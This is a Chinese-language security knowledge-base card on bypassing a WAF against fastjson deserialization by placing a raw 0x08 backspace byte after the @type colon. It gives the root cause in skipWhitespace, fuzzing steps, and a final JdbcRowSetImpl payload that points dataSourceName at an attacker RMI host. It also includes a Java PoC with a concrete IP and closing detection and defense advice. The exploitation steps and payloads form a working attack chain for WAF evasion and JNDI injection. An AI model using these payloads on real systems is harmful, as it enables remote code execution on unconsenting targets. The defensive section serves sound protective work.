---
id: web-java-deser-fastjson-backspace-whitespace-waf-bypass
title: fastjson WAF 拦截 @type 时在冒号后插入 0x08 退格脏字符：skipWhitespace 把 \b/\f 当空白造成解析差异
type: scenario
domain: web
path: web/java/deserialization/fastjson
technique: fastjson-backspace-whitespace-waf-bypass
tags:
- java
- fastjson
- waf-bypass
- parser-differential
- whitespace
- jndi
- fuzz
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1195
  verified_at: '2026-12-13T22:59:08+08:00'
  notes: 已对照原文全文与3张图片核对：01 自写带UI脏字符fuzz工具、02 exp.java中@type冒号后插入0x08的PoC与AutoType开关、03 反编译JSONLexerBase.skipWhitespace判定含空格/CR/LF/TAB/换页0x0c/退格0x08，与卡片根因一致；最终payload与冒号后位置约束属实。原文测试版本1.2.23且手动开AutoType，属测试环境未设affected_versions。与GhostBits卡机制不同（转义还原vs空白字符集合）。
url: /docs/web/java/deserialization/fastjson/web-java-deser-fastjson-backspace-whitespace-waf-bypass/
draft: false
kb_aliases:
- fastjson \b 绕过
- '@type 冒号后插退格'
- skipWhitespace 脏字符
- fastjson 脏字符 fuzz
- "\f 空白绕过"
- 退格字节绕 WAF
---

## 一句话结论

WAF 按严格 JSON 空白与字面关键字拦截 `"@type":"..."` 时，在 `@type` 冒号与值之间插入原始退格字节 `0x08`（或换页 `0x0c`），fastjson 的 `JSONLexerBase.skipWhitespace` 把这些控制字符当空白跳过、仍正常反序列化并触发 AutoType，而 WAF 的字面/正则匹配因多出一个「非空白」字节而失效；脏字符用 fuzz 枚举、以 JNDI 外连（nc/RMI 回调）判定命中。

## 原理

- **WAF 侧假设**：JSON 规范只允许空格、`\t`、`\n`、`\r` 作为空白，因此按 `"@type":"` 或 `"@type"\s*:` 匹配的规则不会考虑其它控制字符；插入一个规范之外的字节即可让整串字面量不再连续。
- **fastjson 侧宽松**：`JSONLexerBase.skipWhitespace()` 的判定为 `ch == ' ' || ch == '\r' || ch == '\n' || ch == '\t' || ch == '\f' || ch == '\b'`，除规范空白外还把 `\f`（0x0c）与 `\b`（0x08）当空白跳过。因此 `{"@type":<0x08>"com.sun.rowset.JdbcRowSetImpl",...}` 对 fastjson 是合法可解析的，`@type` 仍被识别并进入 checkAutoType/反序列化流程。
- **位置约束**：脏字符只能放在语法上允许空白的位置（冒号前后、逗号后等），不能插进 key 或字符串内部；原文实测放在冒号后立即生效。
- **为什么成立**：这是 WAF 与解析器对「空白字符集合」的解析差异——WAF 按标准 JSON 词法、fastjson 按自身宽松词法；只要 WAF 不做与后端一致的控制字符归一化，插一个 0x08 就能同时满足「WAF 看不见敏感串」和「后端照常执行」。
- **验证方式**：目标为无回显的命令执行时，可用 JNDI 外连判定——fastjson 对外发起 RMI/DNS 请求说明已走到 lookup，漏洞触发成功；原文因 fuzz 量大、DNS 较慢，用 nc 监听 RMI 端口代替 dnslog。

## 触发条件

- 后端用 fastjson 解析请求体，且存在可用 AutoType gadget（原文 1.2.23 环境，测试时 `ParserConfig.global.setAutoTypeSupport(true)`；实战版本需满足对应 gadget 的 AutoType 条件）。
- 前置 WAF 按字面/严格 JSON 空白匹配 `@type`、类名或协议关键字，且未对控制字符做归一化。
- 攻击者能向注入点发送任意字节的 JSON 体（原始 0x08 字节，而非字面 `\b` 两个字符）。
- 具备外连判定通道（nc 监听 RMI 端口或 DNS 日志）。

## 利用步骤

1. 用普通 payload（如 JdbcRowSetImpl + rmi）确认被 WAF 拦截，确定防护点是 `@type` 与类名。
2. 在 `@type` 冒号前后、逗号后等合法空白位置逐一插入控制字符/脏字符做 fuzz，保持其它部分不变。
3. 每个候选 payload 发送后监听 RMI 端口（nc）或 DNS 日志，收到外连即命中。
4. 原文 fuzz 出可用字符为退格 `0x08`，最终 payload 为 `{"@type":<0x08>"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"rmi://ATTACKER:9999","autoCommit":true}`。
5. 换成真实 RMI/LDAP 恶意服务完成 JNDI 注入，后续按目标环境决定命令执行或回显方式。

## PoC

```text
# 最终绕过 payload（<0x08> 为原始退格字节，不是字面 "\b"）
{"@type":<0x08>"com.sun.rowset.JdbcRowSetImpl","dataSourceName":"rmi://ATTACKER:9999","autoCommit":true}
```

```java
// 本地复现（fastjson 1.2.23，需开启 AutoType）
String poc = "{\"@type\":\b\"com.sun.rowset.JdbcRowSetImpl\",\"dataSourceName\":\"rmi://10.251.0.111:9999\",\"autoCommit\":true}";
ParserConfig.global.setAutoTypeSupport(true);
JSON.parseObject(poc);
```

```java
// 根因：JSONLexerBase.skipWhitespace()
if (this.ch == ' ' || this.ch == '\r' || this.ch == '\n' || this.ch == '\t'
        || this.ch == '\f' || this.ch == '\b') {
    this.next();
    continue;
}
```

说明：仅限授权环境；脏字符的可用集合与 fastjson 版本相关，应以目标同版本 fuzz 验证。

## 变体与关联

- **同函数内的其它宽松空白**：`\f`（0x0c）与 `\b` 同在一个判定分支，同样可作分隔符；不同 fastjson 版本 skipWhitespace 实现可能略有差异，先验证再使用。
- **同一防护目标的其他解析差异**：`\x4_`/`\u๐๐੪๐` 伪造 `@type`、key 下划线归一化、多逗号等见 [[web-java-deser-fastjson-waf-ghostbits-escape]]；本卡是「空白字符集合」维度，与转义维度互补。
- **AutoType 描述符演进**（`L...;`/`LL...;;`/`[`）见 [[web-java-deser-fastjson-autotype-descriptor-bypass-evolution]]；本卡绕过的是 WAF 而非 checkAutoType。
- **脏字符 fuzz 方法论**：把 payload 切成多个可插空白位，逐位枚举控制字符/标点，用外连信号判定，不依赖回显。
- 边界：原文测试版本 1.2.23 且手动开启 AutoType；高版本默认关闭 AutoType 时，需叠加对应版本的 AutoType 绕过链才有最终危害。

## 检测与防御

- **WAF/网关侧**：对 JSON 体按严格词法解析（只允许规范空白），出现 0x08/0x0c 等控制字符直接拒绝；在归一化/解码后再做 `@type` 与类名匹配；不要把「不合法 JSON」直接放行给后端。
- **应用侧**：升级 fastjson 至 SafeMode/安全版本，关闭 AutoType，`@type` 采用白名单；限制 JNDI 外连（出站白名单、禁 rmi/ldap 协议）。
- **检测**：请求体中出现非规范空白字节（0x00-0x1f 中除 0x09/0x0a/0x0d 外）、`@type` 附近控制字符、WAF 放行但后端产生反序列化异常；结合 RMI/LDAP 外连日志与 DNS 异常查询告警。
